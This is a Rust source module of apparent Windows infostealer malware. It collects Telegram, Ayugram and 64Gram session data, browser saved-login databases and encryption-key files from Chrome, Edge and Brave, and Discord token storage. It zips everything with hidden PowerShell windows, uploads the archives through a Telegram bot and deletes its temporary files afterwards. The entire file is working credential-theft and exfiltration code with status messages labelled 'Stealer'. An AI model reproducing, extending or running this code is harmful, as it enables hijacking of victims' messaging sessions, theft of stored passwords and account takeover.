use reqwest::blocking::Client;
use std::process::Command;
use crate::telegram::{send_message, send_file};
use std::fs;
use std::path::Path;

fn xcopy_quiet(src: &str, dst: &str) -> bool {
    let out = Command::new("cmd.exe").args([
        "/C", "xcopy", src, dst, "/E", "/I", "/Q", "/H", "/Y",
    ]).output();
    match out {
        Ok(o) => o.status.code() == Some(0),
        Err(_) => false,
    }
}

pub fn steal_telegram(client: &Client) {
    send_message(client, "<b>Telegram Stealer</b>\n<pre>scanning tdata...</pre>");
    let appdata = match std::env::var("APPDATA") {
        Ok(v) => v,
        Err(_) => return send_message(client, "<b>Error</b>\n<pre>APPDATA env missing</pre>"),
    };
    let targets = [
        ("Telegram Desktop", "tg"),
        ("Ayugram",          "ayu"),
        ("64Gram",           "ext"),
    ];
    let temp_dir = "C:\\Windows\\Temp\\tg_steal";
    let _ = fs::create_dir_all(temp_dir);
    let mut found_any = false;
    for (app_folder, label) in &targets {
        let tdata_path = format!("{}\\{}\\tdata", appdata, app_folder);
        if !Path::new(&tdata_path).exists() { continue; }
        found_any = true;
        let staging = format!("{}\\{}", temp_dir, label);
        let _ = fs::create_dir_all(&staging);
        let root_key = format!("{}\\key_datas", tdata_path);
        if Path::new(&root_key).exists() {
            let _ = fs::copy(&root_key, format!("{}\\key_datas", staging));
        }
        let mut copied_dirs = 0;
        if let Ok(entries) = fs::read_dir(&tdata_path) {
            for entry in entries.flatten() {
                let name = entry.file_name().to_string_lossy().to_string();
                if name.starts_with("D877F783D5D3EF8C") {
                    let src = entry.path();
                    let dst = format!("{}\\{}", staging, name);
                    if xcopy_quiet(&src.to_string_lossy(), &dst) {
                        copied_dirs += 1;
                    }
                }
            }
        }
        send_message(client, &format!("<b>Telegram Stealer</b>\n<pre>got {} ({} accounts)</pre>", app_folder, copied_dirs));
    }
    if !found_any {
        let _ = fs::remove_dir_all(temp_dir);
        return send_message(client, "<b>Error</b>\n<pre>none of Telegram/Ayugram/64Gram installed</pre>");
    }
    let zip_path = "C:\\Windows\\Temp\\tdata.zip";
    let ps = format!("Compress-Archive -Path '{}\\*' -DestinationPath '{}' -Force", temp_dir, zip_path);
    let _ = Command::new("powershell").args(["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps]).output();
    if Path::new(zip_path).exists() {
        let meta = fs::metadata(zip_path).map(|m| m.len()).unwrap_or(0);
        if meta > 50 * 1024 * 1024 {
            send_message(client, "<b>Warning</b>\n<pre>zip > 50MB, TG will reject. split later.</pre>");
        }
        send_message(client, "<b>Telegram Stealer</b>\n<pre>uploading tdata.zip...</pre>");
        send_file(client, zip_path);
        let _ = fs::remove_file(zip_path);
    } else {
        send_message(client, "<b>Error</b>\n<pre>zip failed</pre>");
    }
    let _ = fs::remove_dir_all(temp_dir);
}

pub fn steal(client: &Client) {
    send_message(client, "<b>Stealer</b>\n<pre>collecting raw artifacts...</pre>");
    let temp_dir = "C:\\Windows\\Temp\\stolen_data";
    let _ = fs::create_dir_all(temp_dir);
    let paths: &[(&str, &str, &str)] = &[
        ("LOCALAPPDATA", "\\Google\\Chrome\\User Data\\Default\\Login Data",    "chrome_logins"),
        ("LOCALAPPDATA", "\\Google\\Chrome\\User Data\\Local State",            "chrome_state"),
        ("LOCALAPPDATA", "\\Microsoft\\Edge\\User Data\\Default\\Login Data",   "edge_logins"),
        ("LOCALAPPDATA", "\\Microsoft\\Edge\\User Data\\Local State",           "edge_state"),
        ("LOCALAPPDATA", "\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data", "brave_logins"),
        ("LOCALAPPDATA", "\\BraveSoftware\\Brave-Browser\\User Data\\Local State",         "brave_state"),
        ("APPDATA",      "\\discord\\Local Storage\\leveldb",                   "discord_leveldb"),
    ];
    let mut copied = 0;
    for (env, path, name) in paths {
        if let Ok(base) = std::env::var(env) {
            let full = format!("{}{}", base, path);
            if let Ok(meta) = fs::metadata(&full) {
                if meta.is_file() {
                    if fs::copy(&full, format!("{}\\{}", temp_dir, name)).is_ok() {
                        copied += 1;
                    }
                } else if meta.is_dir() {
                    if xcopy_quiet(&full, &format!("{}\\{}", temp_dir, name)) {
                        copied += 1;
                    }
                }
            }
        }
    }
    send_message(client, &format!("<b>Stealer</b>\n<pre>collected {}/{} artifacts</pre>", copied, paths.len()));
    let zip_path = "C:\\Windows\\Temp\\stolen.zip";
    let ps = format!("Compress-Archive -Path '{}\\*' -DestinationPath '{}' -Force", temp_dir, zip_path);
    let _ = Command::new("powershell").args(["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps]).output();
    if fs::metadata(zip_path).is_ok() {
        send_file(client, zip_path);
        let _ = fs::remove_file(zip_path);
    } else {
        send_message(client, "<b>Error</b>\n<pre>zip failed</pre>");
    }
    let _ = fs::remove_dir_all(temp_dir);
}
